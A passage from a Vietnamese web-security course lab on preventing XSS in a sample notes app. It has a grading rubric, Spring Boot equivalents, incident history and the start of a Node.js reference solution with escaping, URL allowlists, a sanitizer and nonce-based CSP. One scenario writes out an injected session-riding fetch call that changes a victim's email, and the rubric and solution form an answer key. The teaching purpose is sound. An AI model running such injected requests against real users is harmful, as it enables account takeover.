  <div class="lz-step"><span class="lz-k">Gợi ý Bậc 3 · Khối lắp ghép cụ thể</span><span class="lz-t">Đúng API chuẩn của Node.js và chỉ thị CSP</span><span class="lz-d">Dùng <code>crypto.randomBytes(16).toString('base64')</code> sinh nonce 128-bit; xuất <code>script-src 'nonce-...' 'strict-dynamic'</code>, <code>object-src 'none'</code>, <code>base-uri 'none'</code>, <code>frame-ancestors 'none'</code>, <code>connect-src 'self'</code>; đổi tên header sang <code>Content-Security-Policy-Report-Only</code> khi <code>reportOnly: true</code> (lưu ý: <code>report-uri</code> vẫn chạy ở mọi trình duyệt nhưng đã lỗi thời trong CSP3 — trên production nên phát thêm <code>report-to</code> kèm header <code>Reporting-Endpoints</code>); và trong <code>sanitizeCspReport</code>, trả <code>null</code> cho <code>chrome-extension:</code>/<code>moz-extension:</code> rồi cắt <code>?query#hash</code> bằng <code>new URL(u)</code> (<code>origin + pathname</code>).</span></div>
</div>

<h3>Bảng tiêu chí chấm điểm (Rubric — tổng 10 điểm)</h3>
<p>Mỗi dòng trong bảng tiêu chí ánh xạ 1-1 sang đúng một bài test trong <code>03-bo-test-cham-diem.mjs</code>. Xanh đủ 10/10 test là đạt trọn 10,0 điểm.</p>
<table>
  <thead>
    <tr><th>#</th><th>Tiêu chí (gắn với Bài học)</th><th>Kiểm chứng tự động</th><th>Điểm</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td>Vô hiệu hoá Stored &amp; Reflected XSS lúc xuất HTML; giữ nguyên dữ liệu thô trong SQLite (2.1)</td><td>Test #1: mã hoá <code>&lt;svg&gt;</code>/<code>&lt;img&gt;</code>; bản ghi CSDL không bị mã hoá kép</td><td>1,0</td></tr>
    <tr><td>2</td><td>Mô phỏng điểm nhận DOM an toàn vô hiệu hoá HTML từ <code>location.hash</code> (2.1)</td><td>Test #2: kiểm chứng <code>sink === 'textContent'</code> và chuỗi <code>renderedHtmlPreview</code> khớp đúng bản đã thoát không còn thẻ sống (trên trình duyệt thật phải dùng <code>el.textContent = decodeURIComponent(location.hash.slice(1))</code>)</td><td>1,0</td></tr>
    <tr><td>3</td><td>Danh sách trắng URL chặn <code>javascript:</code> ngụy trang, <code>data:</code>, <code>//</code>, <code>/&#92;</code> (2.2)</td><td>Test #3: chặn đủ 5 URL độc; cho qua <code>https:</code>, <code>mailto:</code>, <code>/notes/42</code></td><td>1,0</td></tr>
    <tr><td>4</td><td>Danh sách trắng prop chặn <code>onClick</code> / <code>dangerouslySetInnerHTML</code> + bảo vệ link ngoài (2.2)</td><td>Test #4: loại prop nguy hiểm; tự gắn <code>rel="noopener noreferrer"</code></td><td>1,0</td></tr>
    <tr><td>5</td><td>SSR JSON-LD chặn phá thẻ <code>&lt;/script&gt;</code> mà vẫn là JSON hợp lệ (2.2)</td><td>Test #5: thoát <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code>, <code>U+2028/2029</code>; <code>JSON.parse</code> khôi phục nguyên vẹn</td><td>1,0</td></tr>
    <tr><td>6</td><td>Markdown → làm sạch allowlist chặn script/event/link <code>javascript:</code> (2.3)</td><td>Test #6: giữ <code>&lt;strong&gt;</code>/<code>&lt;em&gt;</code>/<code>&lt;code&gt;</code>/<code>&lt;a&gt;</code> sạch; chặn mọi mã độc</td><td>1,0</td></tr>
    <tr><td>7</td><td>Chặn DOM Clobbering (tước <code>id</code>/<code>name</code>) &amp; không sửa chuỗi sau làm sạch (2.3)</td><td>Test #7: xoá <code>id="APP_CONFIG"</code>; giữ nguyên chuỗi <code>{{BADGE}}</code></td><td>1,0</td></tr>
    <tr><td>8</td><td>Strict CSP sinh nonce 128-bit riêng mỗi request và đủ chỉ thị cốt lõi (2.4)</td><td>Test #8: nonce 16 byte khác nhau + <code>'strict-dynamic'</code> + không <code>'unsafe-*'</code></td><td>1,0</td></tr>
    <tr><td>9</td><td>Strict CSP thực thi đúng nonce, chặn vượt JSONP, <code>&lt;base&gt;</code>, <code>&lt;object&gt;</code> và tuồn dữ liệu (2.4)</td><td>Test #9: cho qua nonce hợp lệ &amp; fetch cùng nguồn; chặn 5 mũi tấn công</td><td>1,0</td></tr>
    <tr><td>10</td><td>Chế độ Report-Only + bộ lọc báo cáo CSP loại nhiễu extension &amp; che token URL (2.4)</td><td>Test #10: phát header Report-Only; bỏ <code>chrome-extension:</code>; xoá <code>?token=</code></td><td>1,0</td></tr>
  </tbody>
</table>

<h3>Bên Spring Boot / Java: 4 chốt vá XSS &amp; CSP tương đương trong cùng một sprint</h3>
<p>Vì bạn cũng học thêm Spring Boot (<a href="/courses/spring-boot">khoá Spring Boot</a>), hãy thấy rằng bốn biên phòng thủ của Chương 2 bên Java hoàn toàn giống hệt — chỉ đổi tên thư viện và API. Giải thích nhanh vài cú pháp Java bên dưới: <code>@Service</code> đăng ký một bean dịch vụ dùng chung trong Spring; <code>OncePerRequestFilter</code> là bộ lọc đảm bảo chạy đúng một lần cho mỗi HTTP request để tạo nonce mới; còn <code>PolicyFactory</code> là đối tượng chính sách danh sách trắng bất biến của <strong>OWASP Java HTML Sanitizer</strong>. <em>(Đoạn mã Java minh hoạ này không chạy trong bài lab Node.js; nó phủ cùng bốn biên phòng thủ — xem hai ghi chú nhỏ về khác biệt thư viện ngay dưới khối mã.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Minh hoạ tương đương trên Spring Boot 3+ / Spring Security 6+ (không chạy trong bài)</span>
<span class="tok-comment">// 1. Bài 2.1 (Thymeleaf): LUÔN dùng th:text, KHÔNG dùng th:utext cho bình luận/từ khoá</span>
<span class="tok-comment">//    &lt;div class="banner" th:text="'Results for: ' + &#36;{rawQuery}"&gt;&lt;/div&gt;</span>

<span class="tok-comment">// 2. Bài 2.2 (Danh sách trắng URL chặn javascript:, data:, // và /&#92;)</span>
public String safeHref(String rawUrl) {
    if (rawUrl == null) return "#";
    String cleaned = rawUrl
        .replaceAll("^[&#92;&#92;u0000-&#92;&#92;u0020]+|[&#92;&#92;u0000-&#92;&#92;u0020]+$", "")
        .replaceAll("[&#92;&#92;u0009&#92;&#92;u000A&#92;&#92;u000D]", "");
    if (cleaned.startsWith("/") &amp;&amp; !cleaned.startsWith("//") &amp;&amp; !cleaned.startsWith("/&#92;&#92;")) {
        return cleaned;
    }
    try {
        URI uri = URI.create(cleaned);
        String scheme = uri.getScheme();
        if ("https".equalsIgnoreCase(scheme) || "http".equalsIgnoreCase(scheme) || "mailto".equalsIgnoreCase(scheme)) {
            return uri.toASCIIString();
        }
    } catch (IllegalArgumentException ignored) {}
    return "#";
}

<span class="tok-comment">// 3. Bài 2.3 (CommonMark -&gt; OWASP Java HTML Sanitizer theo allowlist, không sửa hậu làm sạch)</span>
@Service
public class SafeNoteMarkdownService {
    private final Parser mdParser = Parser.builder().build();
    private final HtmlRenderer mdRenderer = HtmlRenderer.builder()
        .escapeHtml(true).sanitizeUrls(true).build();
    private final PolicyFactory policy = new HtmlPolicyBuilder()
        .allowElements("p", "strong", "em", "code", "ul", "li", "a", "br")
        .allowUrlProtocols("https", "http", "mailto")
        .allowAttributes("href").onElements("a")
        .requireRelNofollowOnLinks() <span class="tok-comment">// chỉ thêm rel="nofollow"; muốn đủ noopener noreferrer ugc phải viết thêm AttributePolicy</span>
        .toFactory();

    public String renderSafe(String rawMarkdown) {
        String html = mdRenderer.render(mdParser.parse(rawMarkdown == null ? "" : rawMarkdown));
        return policy.sanitize(html);
    }
}

<span class="tok-comment">// 4. Bài 2.4 (Bộ lọc sinh nonce 128-bit từng request + Strict CSP / Report-Only)</span>
@Component
public class StrictCspNonceFilter extends OncePerRequestFilter {
    private final SecureRandom secureRandom = new SecureRandom();

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        byte[] bytes = new byte[16];
        secureRandom.nextBytes(bytes);
        String nonce = Base64.getEncoder().encodeToString(bytes);
        req.setAttribute("cspNonce", nonce);
        String policy = "default-src 'none'; script-src 'nonce-" + nonce + "' 'strict-dynamic'; "
            + "style-src 'self' 'nonce-" + nonce + "'; connect-src 'self'; "
            + "object-src 'none'; base-uri 'none'; frame-ancestors 'none'; report-uri /api/csp-report";
        <span class="tok-comment">// Production nên phát thêm report-to + header Reporting-Endpoints, rồi chuyển sang Enforce sau giai đoạn ngâm</span>
        res.setHeader("Content-Security-Policy-Report-Only", policy);
        chain.doFilter(req, res);
    }
}</code></pre>
<ul>
  <li><strong>Ghi chú mục 2 (<code>java.net.URI</code> khác WHATWG <code>URL</code>):</strong> <code>java.net.URI</code> phân tích theo chuẩn <strong>RFC 3986</strong> chứ không phải chuẩn WHATWG URL của trình duyệt/Node. Vì ký tự gạch chéo ngược <code>&#92;</code> bị cấm trong RFC 3986, chuỗi như <code>/&#92;evil.example</code> khiến <code>URI.create(cleaned)</code> ném <code>IllegalArgumentException</code> — bắt ngoại lệ này và trả về <code>"#"</code> là hành vi an toàn mong đợi (hỗ trợ thêm cho chốt <code>!cleaned.startsWith("/&#92;&#92;")</code>). Ngoài ra <code>toASCIIString()</code> không tự kiểm phần <code>userinfo</code> (dạng <code>user@host</code>), nên hãy kiểm thêm <code>uri.getRawUserInfo() == null</code> nếu ứng dụng cấm nhúng thông tin đăng nhập trong URL.</li>
  <li><strong>Ghi chú mục 3 (mặc định của <code>HtmlPolicyBuilder</code> &amp; thuộc tính <code>rel</code>):</strong> <code>HtmlPolicyBuilder</code> bắt đầu từ danh sách trắng rỗng nên mặc định đã <strong>không cho phép</strong> <code>id</code> và <code>name</code> (tự chặn DOM Clobbering). Tuy nhiên, <code>requireRelNofollowOnLinks()</code> ở đây <em>chỉ</em> gắn <code>rel="nofollow"</code> (khác bản Node phát đủ <code>rel="noopener noreferrer ugc nofollow"</code>); nếu cần đủ bộ <code>rel</code> (đặc biệt khi cho phép <code>target="_blank"</code>), phải viết thêm một <code>AttributePolicy</code> riêng trong Java.</li>
</ul>

<h3>Góc thực tế: liên hệ sự cố thật, "nếu… thì sao" và ở công ty làm thế nào</h3>
<p>Cả bốn lỗi bạn vừa tự tay khai thác trên CampusNotes đều bắt nguồn từ những sự cố thật đã làm chao đảo các hệ thống lớn và cả dự án sinh viên ngoài đời:</p>
<ul>
  <li><strong>Stored XSS &amp; bộ lọc danh sách đen vỡ trận (Lỗi 1 &amp; Lỗi 3):</strong> sự cố kinh điển <strong>Samy Worm trên MySpace (tháng 10/2005)</strong> đã vượt qua bộ lọc danh sách đen thẻ HTML của MySpace để tự lan sang hơn một triệu hồ sơ chỉ trong khoảng hai mươi giờ. Ngay cả thư viện chuyên nghiệp cũng phải cảnh giác với biến thể nâng cao — <strong>CVE-2020-26870</strong> (DOMPurify bản nhỏ hơn <code>2.0.17</code>, công bố cuối tháng 9 – đầu tháng 10/2020 và đã vá ở DOMPurify <code>2.0.17</code>, do Michał Bentkowski tại Securitum phát hiện) chứng minh lỗi nhầm lẫn không gian tên HTML/MathML có thể kích hoạt <strong>Mutation XSS (mXSS — XSS đột biến)</strong>, giải thích vì sao phải luôn cập nhật thư viện làm sạch và tuyệt đối không chỉnh sửa chuỗi HTML sau bước làm sạch.</li>
  <li><strong>Cửa thoát hiểm của React &amp; Next.js (Lỗi 2):</strong> framework chỉ tự thoát chữ thường trong JSX, không bảo vệ mọi điểm thoát. <strong>CVE-2018-6341</strong> (vá trong <code>react-dom</code> <code>16.0.1</code>, <code>16.1.2</code>, <code>16.2.1</code>, <code>16.3.3</code> và <code>16.4.2</code> vào tháng 8/2018) gây XSS lúc SSR khi tên thuộc tính do kẻ tấn công kiểm soát lọt qua cú pháp trải prop (spread props). Gần đây hơn, <strong>CVE-2026-44580 / GHSA-gx5p-jg67-6x7h</strong> (công bố tháng 5/2026, ảnh hưởng Next.js <code>&gt;= 13.0.0, &lt; 15.5.16</code> và <code>&gt;= 16.0.0, &lt; 16.2.5</code>, vá ở <code>15.5.16</code> và <code>16.2.5</code>) cho thấy lỗi phá vỡ ngữ cảnh thẻ script khi SSR ở <code>next/script</code> (<code>beforeInteractive</code>) — họ hàng trực tiếp với lỗi nhúng thô JSON-LD.</li>
  <li><strong>CSP yếu và đường tuồn dữ liệu ra ngoài (Lỗi 4):</strong> nghiên cứu của nhóm kỹ sư Google tại ACM CCS 2016 (<em>"CSP Is Dead, Long Live CSP!"</em>) chỉ ra rằng phần lớn chính sách CSP dùng danh sách tên miền ngoài thực tế đều có thể bị vượt qua nhờ endpoint JSONP và script gadget, thúc đẩy cả ngành chuyển sang Strict CSP dùng nonce kết hợp <code>'strict-dynamic'</code>. Trong khi đó, ở vụ <strong>British Airways / Magecart (tháng 8–9/2018)</strong>, đoạn mã độc 22 dòng bị chèn vào script trang thanh toán đã gửi thông tin thẻ tới tên miền giả mạo <code>baways.com</code>; dù CSP tự nó không chặn được một script vốn đã được tin cậy nhưng bị kẻ tấn công sửa lén (phải dùng thêm SRI — Subresource Integrity hoặc tự host bản đã kiểm soát), việc siết chặt <code>connect-src</code> và <code>form-action</code> thu hẹp mạnh đường tuồn dữ liệu và lập tức bắn báo cáo vi phạm.</li>
  <li><strong>Bài học từ dự án sinh viên chạy thật (ví dụ nội bộ trong sổ lỗi khoá học — không phải CVE công khai):</strong> trên một hệ thống web sinh viên đang vận hành thật, buổi rà soát ngày <code>14/11/2026</code> (tái hiện trên MinIO lab, chưa ghi nhận khai thác trên production) phát hiện hai luồng tải tệp ký sẵn (presigned upload) lên object storage ký nguyên kiểu <code>Content-Type</code> do client khai, cho phép tải tệp chủ động <code>HTML/SVG/JS</code> vào chung tên miền media — một cánh cửa Stored XSS mà không bộ lọc Markdown nào cứu nổi nếu đường tải lên không hạ kiểu chủ động về <code>application/octet-stream</code> (xem sâu ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>). Ở cùng dự án đó (<code>02/07/2026</code>), việc chuyển lệnh gọi API GIF bên thứ ba từ trình duyệt (<code>NEXT_PUBLIC_*</code>) sang proxy backend (<code>/api/v1/gifs</code>) mang lại lợi ích kép: vừa giấu khoá bí mật khỏi trình duyệt vừa giữ chặt <code>connect-src 'self'</code>. Còn lỗi ngày <code>15/11/2026</code> (client và máy chủ kiểm hai ngưỡng luật khác nhau) nhắc ta không bao giờ để chính sách làm sạch bị lệch giữa frontend và backend.</li>
  <li><strong>Tình huống "nếu… thì sao":</strong> <em>Nếu mình chỉ bật cờ <code>HttpOnly</code> cho cookie phiên đăng nhập rồi kệ XSS thì sao?</em> Kẻ tấn công chẳng cần đọc <code>document.cookie</code> vẫn chiếm được tài khoản — bằng kỹ thuật <strong>Session Riding (mượn phiên)</strong>, mã JavaScript chèn vào sẽ gọi <code>fetch('/api/change-email', { method: 'POST', credentials: 'include' })</code> ngay trong trình duyệt nạn nhân, tự động đính kèm cookie <code>HttpOnly</code> và đọc luôn mã CSRF token đang nằm trong DOM. <em>Còn nếu bật thẳng Strict CSP chế độ Enforce vào chiều thứ Sáu thì sao?</em> Script thống kê nội tuyến hoặc khung thanh toán bên thứ ba sẽ âm thầm gãy trên máy người dùng thật — đó là lý do đội kỹ sư luôn ngâm ở <code>Content-Security-Policy-Report-Only</code> trước.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tin rằng "dùng React + cookie HttpOnly" là XSS hết nguy hiểm.</strong> React chỉ tự thoát văn bản thường trong JSX và <code>HttpOnly</code> chỉ che cookie khỏi <code>document.cookie</code>, chứ cả hai đều không chặn được <code>href="javascript:..."</code>, <code>dangerouslySetInnerHTML</code> chưa làm sạch, cú phá thẻ SSR JSON-LD hay Session Riding gọi API thay mặt nạn nhân. Phòng thủ nhiều lớp (Defence in Depth) đòi hỏi đủ cả bốn tầng của Chương 2 đứng cùng nhau — rồi ghép tiếp với cookie an toàn (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>) và chống CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>).</p></div>

<h4>Ở công ty làm thế nào</h4>
<p>Tại các đội ngũ Node.js/Next.js và Spring Boot chuyên nghiệp, phòng thủ XSS chạy bằng hàng rào tự động chứ không trông chờ trí nhớ lập trình viên: (1) luật ESLint như <code>react/no-danger</code>, <code>no-script-url</code> cùng Semgrep/CodeQL (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) tự bắt các điểm nhận nguy hiểm ngay trên pull request; (2) một module dùng chung duy nhất (<code>lib/sanitize.ts</code>) giữ toàn bộ cấu hình <code>DOMPurify</code> / <code>sanitize-html</code> và được gác bởi <code>CODEOWNERS</code>; (3) Dependabot/Renovate (<a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>) cập nhật liên tục thư viện làm sạch mỗi khi có bản vá mXSS; (4) đúng một tầng duy nhất (middleware ứng dụng hoặc reverse proxy, tránh hai nơi đè header lẫn nhau) phát Strict CSP sau 1–2 tuần chạy <code>Report-Only</code>; và (5) bộ test hồi quy bảo mật như <code>03-bo-test-cham-diem.mjs</code> chạy tự động trong mỗi lần build CI.</p>

<h4>Phỏng vấn viên sẽ hỏi</h4>
<ol>
  <li><strong>"Hệ thống bên mình đã dùng truy vấn SQL tham số hoá, frontend React và cookie <code>HttpOnly</code>. Liệu vẫn có thể bị chiếm tài khoản bằng XSS không?"</strong><br><em>Hướng trả lời ngắn gọn:</em> Có. Tham số hoá SQL chặn SQLi chứ không chặn Stored XSS; React vẫn có các cửa thoát hiểm (<code>dangerouslySetInnerHTML</code>, <code>href="javascript:"</code>, DOM ref trực tiếp, spread props, vỡ thẻ SSR JSON-LD); còn <code>HttpOnly</code> chỉ ngăn đọc <code>document.cookie</code> — mã độc vẫn thực hiện được hành động đã đăng nhập bằng Session Riding và đọc CSRF token từ DOM.</li>
  <li><strong>"Vì sao phải chuyển Markdown sang HTML trước rồi mới làm sạch, và vì sao cấm sửa chuỗi HTML sau bước làm sạch?"</strong><br><em>Hướng trả lời ngắn gọn:</em> Nếu làm sạch trên chuỗi Markdown thô, link độc kiểu <code>[nhấn vào](javascript:...)</code> vẫn lọt qua và các ký tự cú pháp Markdown như <code>&gt;</code> (trích dẫn) bị phá hỏng. Ngược lại, sửa chuỗi HTML <em>sau</em> khi làm sạch sẽ phá vỡ đảm bảo của bộ phân tích cú pháp, có thể ghép lại thẻ sống hoặc kích hoạt Mutation XSS (mXSS) khi trình duyệt đọc lại.</li>
  <li><strong>"Vì sao Strict CSP dùng nonce + <code>'strict-dynamic'</code> tốt hơn việc liệt kê danh sách tên miền CDN tin cậy?"</strong><br><em>Hướng trả lời ngắn gọn:</em> Danh sách tên miền rất giòn và thường bị vượt qua qua endpoint JSONP, script gadget hoặc tệp người dùng tải lên trên chính miền đó. Một nonce ngẫu nhiên 128-bit riêng mỗi request đi kèm <code>'strict-dynamic'</code>, <code>object-src 'none'</code> và <code>base-uri 'none'</code> chỉ tin script có bằng chứng mật mã — và đội ngũ luôn triển khai an toàn qua <code>Content-Security-Policy-Report-Only</code> trước khi bật chế độ Enforce.</li>
  <li><strong>"Encode (mã hoá) với sanitize (làm sạch) khác nhau thế nào? Khi nào dùng cái nào?"</strong><br><em>Hướng trả lời ngắn gọn:</em> Dùng <strong>encode theo ngữ cảnh</strong> khi dữ liệu là văn bản thuần (bình luận, tên người dùng, từ khoá tìm kiếm) — mọi ký tự đặc biệt như <code>&lt;</code> biến thành chữ trơ, không có thẻ HTML nào được dựng. Chỉ dùng <strong>sanitize theo allowlist</strong> (<code>DOMPurify</code> / <code>sanitize-html</code> / OWASP Java HTML Sanitizer) khi tính năng thật sự phải giữ một phần HTML định dạng (Markdown, bài viết rich-text), phân tích cú pháp rồi chỉ giữ đúng thẻ, thuộc tính và giao thức URL nằm trong danh sách trắng.</li>
  <li><strong>"Trusted Types là gì và bổ trợ cho CSP ra sao?"</strong><br><em>Hướng trả lời ngắn gọn:</em> <strong>Trusted Types</strong> (bật bằng <code>require-trusted-types-for 'script'</code> và <code>trusted-types &lt;tên-chính-sách&gt;</code>) khoá các điểm nhận DOM XSS nguy hiểm như <code>innerHTML</code> để trình duyệt từ chối chuỗi thô ngay lúc chạy và chỉ nhận đối tượng có kiểu do một chính sách đã kiểm duyệt tạo ra (ví dụ chính sách bọc <code>DOMPurify</code>). Trong khi CSP kiểm soát script nào được tải/chạy, Trusted Types chặn lỗi DOM XSS ngay trước khi HTML độc kịp lọt vào DOM.</li>
</ol>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Hãy đối chiếu tệp <code>my-fix.mjs</code> của bạn với lời giải chuẩn dưới đây. Lưu ý cực kỳ quan trọng ở phần Vá 3: <code>sanitizeHtmlAllowlist</code> là bộ lọc giảng dạy không cài gói để bài lab chạy ngay bằng Node.js thuần — khi đem lên sản phẩm thật, bắt buộc thay hàm đó bằng thư viện chuẩn công nghiệp <strong>DOMPurify</strong> (hoặc <strong>sanitize-html</strong> trên Express, hay <strong>OWASP Java HTML Sanitizer</strong> trên Spring Boot).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-2-5-lab/02-loi-giai-va-chuan.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-2-5-lab/02-loi-giai-va-chuan.mjs</span>
<span class="tok-comment">// Lời giải tham khảo Lab 2: "CampusNotes" đã tăng cứng (Node.js thuần, CHỈ CHẠY CỤC BỘ).</span>
<span class="tok-comment">// LƯU Ý: Bộ làm sạch HTML theo allowlist dưới đây chỉ để học không cần npm;</span>
<span class="tok-comment">// trên sản phẩm Node.js / React / Next.js thật, LUÔN dùng DOMPurify hoặc sanitize-html.</span>
import crypto from 'node:crypto';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { fileURLToPath } from 'node:url';

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// VÁ 1 (Bài 2.1): Mã hoá HTML đúng ngữ cảnh &amp; điểm nhận văn bản DOM an toàn</span>
<span class="tok-comment">// =========================================================================</span>
export function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

export function renderSearchAndCommentsSafe(conn, { rawQuery = '', rawHash = '' } = {}) {
  const rows = conn.prepare('SELECT id, author, body FROM comments ORDER BY id').all();
  const safeQuery = escapeHtml(rawQuery);
  const searchBanner = &#96;&lt;div class="banner"&gt;Results for: &#36;{safeQuery}&lt;/div&gt;&#96;;

  <span class="tok-comment">// Chỉ mã hoá đúng lúc xuất HTML; giữ nguyên chuỗi thô gốc trong SQLite</span>
  const commentList = rows
    .map((r) =&gt; &#96;&lt;li&gt;&lt;strong&gt;&#36;{escapeHtml(r.author)}:&lt;/strong&gt; &#36;{escapeHtml(r.body)}&lt;/li&gt;&#96;)
    .join('&#92;n');

  <span class="tok-comment">// Mô phỏng điểm nhận văn bản DOM (Node.js không có DOM trình duyệt).</span>
  <span class="tok-comment">// Trên trình duyệt thật, gán thẳng: el.textContent = decodeURIComponent(location.hash.slice(1))</span>
  const rawFragment = rawHash.startsWith('#') ? rawHash.slice(1) : rawHash;
  let decodedNotice = rawFragment;
  try {
    decodedNotice = decodeURIComponent(rawFragment);
  } catch {
    decodedNotice = rawFragment;
  }
  const domNoticeTextNode = {
    sink: 'textContent',
    text: decodedNotice,
    renderedHtmlPreview: &#96;&lt;div id="notice"&gt;&#36;{escapeHtml(decodedNotice)}&lt;/div&gt;&#96;,
  };
  return { searchBanner, commentList, domNoticeTextNode };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// VÁ 2 (Bài 2.2): Allowlist giao thức URL, Allowlist prop, SSR JSON-LD an toàn</span>
<span class="tok-comment">// =========================================================================</span>
const ALLOWED_PROTOCOLS = new Set(['http:', 'https:', 'mailto:']);
const ALLOWED_CARD_PROPS = new Set(['className', 'title', 'aria-label']);

export function safeHref(rawUrl) {
  if (typeof rawUrl !== 'string') return '#';
  <span class="tok-comment">// Theo đúng tiền xử lý WHATWG URL: cắt ký tự điều khiển C0 &amp; dấu cách ở hai đầu,</span>
  <span class="tok-comment">// và xoá tab/LF/CR ở mọi vị trí trong chuỗi.</span>
  const cleaned = rawUrl
    .replace(/^[&#92;u0000-&#92;u0020]+|[&#92;u0000-&#92;u0020]+$/g, '')
    .replace(/[&#92;u0009&#92;u000A&#92;u000D]/g, '');

  if (!cleaned) return '#';

  <span class="tok-comment">// Cho phép đường dẫn tương đối bắt đầu bằng đúng 1 dấu '/', chặn cả '//' và '/&#92;'</span>
  if (/^&#92;/(?![/&#92;&#92;])/.test(cleaned)) {
    return cleaned;
  }
  <span class="tok-comment">// Cho phép neo nội trang an toàn</span>
  if (/^#[A-Za-z0-9_-]+$/.test(cleaned)) {
    return cleaned;
  }

  try {
    const parsed = new URL(cleaned);
    if (ALLOWED_PROTOCOLS.has(parsed.protocol)) {
      return parsed.href;
    }
  } catch {
    return '#';
  }
  return '#';
}

export function safeJsonLd(data) {
  return JSON.stringify(data)
    .replaceAll('&lt;', '&#92;&#92;u003c')
    .replaceAll('&gt;', '&#92;&#92;u003e')
    .replaceAll('&amp;', '&#92;&#92;u0026')
    .replaceAll('&#92;u2028', '&#92;&#92;u2028')
    .replaceAll('&#92;u2029', '&#92;&#92;u2029');
}

export function renderAuthorCardAndJsonLdSafe(author, extraProps = {}, seoData = {}) {
  const safeUrl = safeHref(author?.website);
  const safeName = escapeHtml(author?.name ?? 'Anonymous');

  <span class="tok-comment">// Danh sách trắng prop chặt (chặn dangerouslySetInnerHTML, on*, __proto__)</span>
  const safeAttrs = [];
  if (extraProps &amp;&amp; typeof extraProps === 'object' &amp;&amp; !Array.isArray(extraProps)) {
    for (const key of Object.keys(extraProps)) {
      if (!ALLOWED_CARD_PROPS.has(key)) continue;
      const val = extraProps[key];
      if (typeof val !== 'string') continue;
      const attrName = key === 'className' ? 'class' : key;
      safeAttrs.push(&#96;&#36;{attrName}="&#36;{escapeHtml(val)}"&#96;);
    }
  }

  const isExternal = safeUrl.startsWith('http://') || safeUrl.startsWith('https://');
  if (isExternal) {
    safeAttrs.push('target="_blank"');
    safeAttrs.push('rel="noopener noreferrer"');
  }

  const attrString = safeAttrs.length ? ' ' + safeAttrs.join(' ') : '';
  const linkHtml = &#96;&lt;a href="&#36;{escapeHtml(safeUrl)}"&#36;{attrString}&gt;&#36;{safeName}&lt;/a&gt;&#96;;
  const jsonLdTag = &#96;&lt;script type="application/ld+json"&gt;&#36;{safeJsonLd(seoData)}&lt;/script&gt;&#96;;
  return { safeUrl, linkHtml, jsonLdTag };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// VÁ 3 (Bài 2.3): Render Markdown TRƯỚC rồi mới làm sạch theo allowlist (không sửa sau)</span>
<span class="tok-comment">// =========================================================================</span>
const ALLOWED_HTML_TAGS = new Set(['p', 'strong', 'em', 'code', 'ul', 'li', 'a', 'br']);
const VOID_TAGS = new Set(['br']);
const STRIP_WITH_CONTENT_TAGS = new Set(['script', 'style', 'iframe', 'svg', 'math', 'noscript', 'textarea']);

function sanitizeHtmlAllowlist(dirtyHtml) {
  <span class="tok-comment">// Bộ làm sạch theo token phục vụ giảng dạy (không cần cài gói).</span>
  <span class="tok-comment">// Quy tắc production: thay hàm này bằng DOMPurify hoặc sanitize-html!</span>
  const tokenRe = /&lt;&#92;/?([a-zA-Z][a-zA-Z0-9-]*)(&#92;s[^&gt;]*?)?&#92;/?&gt;|[^&lt;]+|&lt;/g;
  const output = [];
  const openStack = [];
  let skipDepth = 0;
  let skipTag = null;

  for (const match of dirtyHtml.matchAll(tokenRe)) {
    const raw = match[0];
    const tagName = match[1]?.toLowerCase();
    const rawAttrs = match[2] ?? '';

    if (!tagName) {
      if (skipDepth === 0) {
        output.push(escapeHtml(raw));
      }
      continue;
    }

    const isClosing = raw.startsWith('&lt;/');

    if (skipDepth &gt; 0) {
      if (!isClosing &amp;&amp; tagName === skipTag) skipDepth++;
      else if (isClosing &amp;&amp; tagName === skipTag) {
        skipDepth--;
        if (skipDepth === 0) skipTag = null;
      }
      continue;
    }

    if (!isClosing &amp;&amp; STRIP_WITH_CONTENT_TAGS.has(tagName)) {
      skipTag = tagName;
      skipDepth = 1;
      continue;
    }

    if (!ALLOWED_HTML_TAGS.has(tagName)) {
      <span class="tok-comment">// Bỏ mọi thẻ không nằm trong allowlist (img, details, iframe, form...)</span>
      continue;
    }

    if (isClosing) {
      const idx = openStack.lastIndexOf(tagName);
      if (idx !== -1) {
        while (openStack.length &gt; idx) {
          output.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
        }
      }
      continue;
    }

    if (VOID_TAGS.has(tagName)) {
      output.push(&#96;&lt;&#36;{tagName}&gt;&#96;);
      continue;
    }

    if (tagName === 'a') {
      <span class="tok-comment">// Chỉ cho phép href (qua safeHref); tước bỏ id, name, style, on* (chặn DOM Clobbering &amp; XSS)</span>
      const hrefMatch = rawAttrs.match(/&#92;bhref&#92;s*=&#92;s*(?:"([^"]*)"|'([^']*)'|([^&#92;s"'=&lt;&gt;&#96;]+))/i);
      const candidateHref = hrefMatch ? (hrefMatch[1] ?? hrefMatch[2] ?? hrefMatch[3] ?? '') : '';
      const cleanHref = safeHref(candidateHref);
      output.push(&#96;&lt;a href="&#36;{escapeHtml(cleanHref)}" rel="noopener noreferrer ugc nofollow"&gt;&#96;);
      openStack.push('a');
    } else {
      <span class="tok-comment">// Thẻ định dạng không nhận bất kỳ thuộc tính nào (xoá sạch onclick, id, name, style)</span>
      output.push(&#96;&lt;&#36;{tagName}&gt;&#96;);
      openStack.push(tagName);
    }
  }

  while (openStack.length &gt; 0) {
